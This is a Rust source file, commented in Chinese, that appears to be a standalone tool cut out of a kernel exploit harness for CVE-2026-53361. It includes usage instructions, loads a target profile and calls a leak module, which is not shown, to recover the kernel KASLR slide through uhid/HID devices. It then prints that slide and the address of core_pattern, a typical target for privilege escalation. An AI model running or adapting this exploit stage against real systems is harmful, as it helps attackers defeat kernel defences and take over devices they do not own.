//! 独立 KASLR slide 提取工具 —— 从 CVE-2026-53361 harness 的 kaslrleak 命令抽出。
//! 只依赖 evdev/hid/uhid/trace/profile/leak 六个模块，不含提权链主体。
//! 用法: kaslrleak --profile <ek53361-*.profile>
//! 输出: [kaslrleak] slide=0x... OK (2MB aligned)
#[path = "../evdev.rs"] mod evdev;
#[path = "../hid.rs"] mod hid;
#[path = "../uhid.rs"] mod uhid;
#[path = "../trace.rs"] mod trace;
#[path = "../profile.rs"] mod profile;
#[path = "../leak.rs"] mod leak;

use std::env;

fn main() {
    let args: Vec<String> = env::args().skip(1).collect();
    let mut i = 0usize;
    while i < args.len() {
        if args[i] == "--profile" && i + 1 < args.len() {
            let path = args[i + 1].clone();
            match profile::Profile::load(&path) {
                Ok(p) => { profile::set(p); eprintln!("[kaslrleak] profile {path}"); }
                Err(e) => { eprintln!("[kaslrleak] profile error: {e}"); std::process::exit(2); }
            }
            i += 2;
        } else {
            i += 1;
        }
    }
    let link = profile::get().worker_cfi_link;
    match leak::kaslr_slide(link) {
        Ok((slide, uhid_base, worker)) => {
            println!("[kaslrleak] worker=0x{worker:016x} uhid=0x{uhid_base:016x}");
            println!("[kaslrleak] slide=0x{slide:x} OK (2MB aligned)");
            println!("[kaslrleak] core_pattern.mode=0x{:x}", 0xffffffc082633decu64.wrapping_add(slide));
        }
        Err(e) => { println!("[kaslrleak] failed: {e}"); std::process::exit(1); }
    }
}
